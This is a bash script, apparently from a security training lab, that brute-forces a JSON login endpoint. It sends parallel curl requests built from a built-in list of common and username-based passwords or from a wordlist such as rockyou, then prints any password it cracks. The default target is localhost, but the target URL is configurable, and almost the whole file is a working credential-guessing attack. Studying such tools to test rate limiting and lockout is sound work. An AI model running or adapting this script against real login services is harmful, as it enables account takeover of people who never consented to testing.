#!/usr/bin/env bash
# =============================================================================
# Lab: Real brute-force login demo (no rate limiting / lockout)
# Endpoint: POST /api/auth/login  JSON {"username","password"}
# Usage:
#   ./01_brute_force_login_real.sh <username> [wordlist_file]
#
# Examples:
#   ./01_brute_force_login_real.sh alice
#   ./01_brute_force_login_real.sh admin /usr/share/wordlists/rockyou.txt
#   PARALLEL=10 ./01_brute_force_login_real.sh alice wordlist.txt
#
# WARNING: For authorized lab use only. Do NOT run against any system
#          you do not own or have explicit written permission to test.
# =============================================================================
set -euo pipefail

BASE_URL="${BASE_URL:-http://127.0.0.1:8000}"
USER="${1:-alice}"
WORDLIST="${2:-}"
PARALLEL="${PARALLEL:-5}"       # concurrent requests
DELAY="${DELAY:-0}"             # seconds between attempts (0 = no delay)
TIMEOUT="${TIMEOUT:-5}"         # curl connect+read timeout per request

# ---------- colour helpers ----------
RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
CYAN='\033[0;36m'; NC='\033[0m'

# ---------- built-in wordlist (fallback if no file given) ----------
BUILTIN_PASSWORDS=(
  # top 50 most common passwords (real-world)
  123456 password 123456789 12345678 12345 1234567 qwerty
  abc123 111111 123123 admin password1 iloveyou 1234567890
  000000 dragon master monkey letmein login welcome
  sunshine princess shadow football charlie donald
  aa123456 pass@123 admin123 root toor test guest
  # common name-based patterns
  "${USER}" "${USER}123" "${USER}1234" "${USER}@123"
  "${USER}2024" "${USER}2025" "${USER}!" "${USER}#1"
  # keyboard walks
  qwerty123 qwertyuiop zxcvbnm asdfghjkl
  # common service defaults
  changeme passw0rd P@ssw0rd P@ssword P@ss123
  1q2w3e4r 1q2w3e 1qaz2wsx
)

# ---------- resolve wordlist ----------
if [[ -n "$WORDLIST" ]]; then
  if [[ ! -f "$WORDLIST" ]]; then
    echo -e "${RED}[!] Wordlist not found: $WORDLIST${NC}" >&2
    exit 1
  fi
  echo -e "${CYAN}[*] Using wordlist: $WORDLIST ($(wc -l < "$WORDLIST") lines)${NC}"
  PASS_SOURCE="file"
else
  echo -e "${YELLOW}[*] No wordlist provided — using built-in ${#BUILTIN_PASSWORDS[@]}-entry list.${NC}"
  echo -e "${YELLOW}    Tip: pass a wordlist as 2nd arg, e.g. /usr/share/wordlists/rockyou.txt${NC}"
  PASS_SOURCE="builtin"
fi

echo -e "${CYAN}[*] Target : ${BASE_URL}/api/auth/login${NC}"
echo -e "${CYAN}[*] Username: ${USER}${NC}"
echo -e "${CYAN}[*] Parallel: ${PARALLEL} workers | Timeout: ${TIMEOUT}s | Delay: ${DELAY}s${NC}"
echo "-------------------------------------------------------------"

# ---------- shared state via temp files ----------
FOUND_FILE=$(mktemp)       # written when password is found
COUNTER_FILE=$(mktemp)     # attempt counter
echo "0" > "$COUNTER_FILE"
START_TS=$(date +%s)

cleanup() {
  rm -f "$FOUND_FILE" "$COUNTER_FILE"
}
trap cleanup EXIT

# ---------- single attempt function (called by xargs workers) ----------
try_password() {
  local pw="$1"
  # Skip blank lines and comments
  [[ -z "$pw" || "$pw" == \#* ]] && return 0
  # Stop if already found
  [[ -s "$FOUND_FILE" ]] && return 0

  local resp http_code
  resp=$(curl -s \
    --max-time "$TIMEOUT" \
    --connect-timeout "$TIMEOUT" \
    -o /tmp/brute_resp_$$.json \
    -w "%{http_code}" \
    -X POST "${BASE_URL}/api/auth/login" \
    -H "Content-Type: application/json" \
    -d "{\"username\":\"${USER}\",\"password\":\"${pw}\"}" 2>/dev/null) || resp="000"

  http_code="$resp"

  # Increment counter
  local count
  count=$(( $(cat "$COUNTER_FILE") + 1 ))
  echo "$count" > "$COUNTER_FILE"

  if [[ "$http_code" == "200" ]]; then
    echo "$pw" > "$FOUND_FILE"
    echo -e "${GREEN}[+] SUCCESS  password='${pw}'  (attempt #${count})${NC}"
    cat /tmp/brute_resp_$$.json 2>/dev/null && echo
  else
    echo -e "[-] attempt #${count}  ${pw}  -> HTTP ${http_code}"
  fi

  rm -f /tmp/brute_resp_$$.json
  [[ "$DELAY" != "0" ]] && sleep "$DELAY"
}
export -f try_password
export BASE_URL USER TIMEOUT DELAY FOUND_FILE COUNTER_FILE
export RED GREEN CYAN YELLOW NC

# ---------- run ----------
if [[ "$PASS_SOURCE" == "file" ]]; then
  # Stream from wordlist through xargs for parallelism
  cat "$WORDLIST" | xargs -P "$PARALLEL" -I{} bash -c 'try_password "$@"' _ {}
else
  # Use built-in array
  printf '%s\n' "${BUILTIN_PASSWORDS[@]}" \
    | xargs -P "$PARALLEL" -I{} bash -c 'try_password "$@"' _ {}
fi

# ---------- summary ----------
END_TS=$(date +%s)
ELAPSED=$(( END_TS - START_TS ))
TOTAL=$(cat "$COUNTER_FILE")

echo "-------------------------------------------------------------"
if [[ -s "$FOUND_FILE" ]]; then
  FOUND_PW=$(cat "$FOUND_FILE")
  echo -e "${GREEN}[✓] Cracked in ${ELAPSED}s after ${TOTAL} attempts.${NC}"
  echo -e "${GREEN}    Username : ${USER}${NC}"
  echo -e "${GREEN}    Password : ${FOUND_PW}${NC}"
else
  echo -e "${RED}[✗] Password not found after ${TOTAL} attempts in ${ELAPSED}s.${NC}"
  echo -e "${YELLOW}    Try a larger wordlist, e.g.:${NC}"
  echo -e "${YELLOW}    ./01_brute_force_login_real.sh ${USER} /usr/share/wordlists/rockyou.txt${NC}"
  exit 1
fi
